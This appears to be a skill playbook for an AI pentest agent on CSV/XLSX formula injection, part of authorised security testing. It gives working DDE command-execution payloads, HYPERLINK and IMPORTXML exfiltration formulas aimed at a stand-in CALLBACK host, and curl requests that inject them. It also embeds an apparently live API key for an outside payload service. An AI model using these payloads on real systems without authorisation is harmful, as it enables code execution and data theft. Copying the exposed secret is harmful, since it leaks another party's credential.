---
name: csv-injection
description: "Detect formula injection in CSV, XLSX, and TSV exports where user-controlled data is included without sanitisation, enabling DDE command execution or data exfiltration."
---

## When to use

Use after loading the owning family playbook: [injection-ssrf](../../injection-ssrf/SKILL.md).
Apply when the application exports user-supplied data to CSV, XLSX, TSV, or any spreadsheet format.
Test fields that accept free text and later appear in exported files: names, descriptions, comments, addresses.
Relevant for applications with reporting, data export, or bulk download features.
Do not pursue if the export sanitises leading special characters (`=`, `+`, `-`, `@`, `\t`, `\r`).

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- List of export endpoints and the fields they include.
- One owned account with write access to fields that appear in exports.
- A sample exported file showing the current format and quoting behaviour.
- An attacker-controlled callback URL for exfiltration confirmation.
- Knowledge of the target spreadsheet application (Excel, Google Sheets, LibreOffice).
- Baseline export with benign data for comparison.
- Evidence storage with redaction rules.
- A stable candidate ID and dedupe key.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world CSV injection payloads:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"CSV Injection","limit":5}'
```

## Procedure

1. **Identify export endpoints.** Map all CSV/XLSX/TSV download URLs and the data fields they contain.
2. **Inject formula prefix characters.** Write `=1+1` into a user-controlled field and export — check if the cell evaluates to `2`.
3. **Test DDE payload.** Inject `=cmd|'/C calc.exe'!A1` and check if it triggers a DDE prompt when opened in Excel.
4. **Test HYPERLINK exfiltration.** Inject `=HYPERLINK("https://CALLBACK/?d="&A1,"Click")` to exfiltrate adjacent cell data.
5. **Test alternative prefixes.** Try `+cmd|'/C calc'!A0`, `-1+cmd|'/C calc'!A0`, `@SUM(1+1)*cmd|'/C calc'!A0`, `\t=1+1`.
6. **Test tab and carriage return injection.** Inject `\t=cmd|'/C calc'!A1` and `\r\n=cmd|'/C calc'!A1` to escape quoting.
7. **Test Google Sheets functions.** Inject `=IMPORTXML("https://CALLBACK","/")` and `=IMPORTRANGE("https://CALLBACK","A1")`.
8. **Check quoting and escaping.** Determine if the application wraps fields in quotes, escapes `=`, or prefixes with `'`.
9. **Verify cross-user impact.** Inject payload in Account A's data and export from Account B (admin export).
10. **Run negative control.** Inject `=1+1` with the application's escaping applied and confirm no evaluation.
11. **Confirm the payload fires.** Open the exported file in the target spreadsheet application and document the behaviour.
12. **Assess severity.** Rate based on whether code execution, data exfiltration, or only cosmetic formula evaluation is possible.
13. **Document the chain.** Record injection field, export endpoint, file format, and spreadsheet behaviour.
14. **Stop at proof.** Do not attempt persistent exploitation or chain beyond the owned accounts.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Inject formula into user profile field

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X PUT -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"name":"=cmd|'"'"'/C calc.exe'"'"'!A1","company":"TestCorp"}' \
  "https://TARGET/api/profile"
```

### Inject HYPERLINK exfiltration formula

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"comment":"=HYPERLINK(\"https://CALLBACK/?d=\"&A1,\"Click here\")"}' \
  "https://TARGET/api/comments"
```

### Inject with alternative prefix (+)

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"description":"+cmd|'"'"'/C calc'"'"'!A0"}' \
  "https://TARGET/api/items"
```

### Download the export and check for formula evaluation

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -H "Authorization: Bearer TOKEN" \
  -o /tmp/export.csv \
  "https://TARGET/api/export?format=csv"
head -5 /tmp/export.csv
```

### Tab-prefixed injection to escape quotes

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"field":"\t=1+1"}' \
  "https://TARGET/api/data"
```

## Evidence requirements

- Injected payload in the user-controlled field (request + response).
- Exported file showing the payload is present without sanitisation.
- Spreadsheet behaviour: screenshot or callback log showing formula evaluation.
- Cross-user export if applicable.
- Negative control with escaping applied.
- File format and application version used for testing.

## Outputs and hand-off

Produce a class-specific note with the injection field, export endpoint, payload type, and demonstrated impact.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md).

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PayloadsAllTheThings CSV Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSV%20Injection
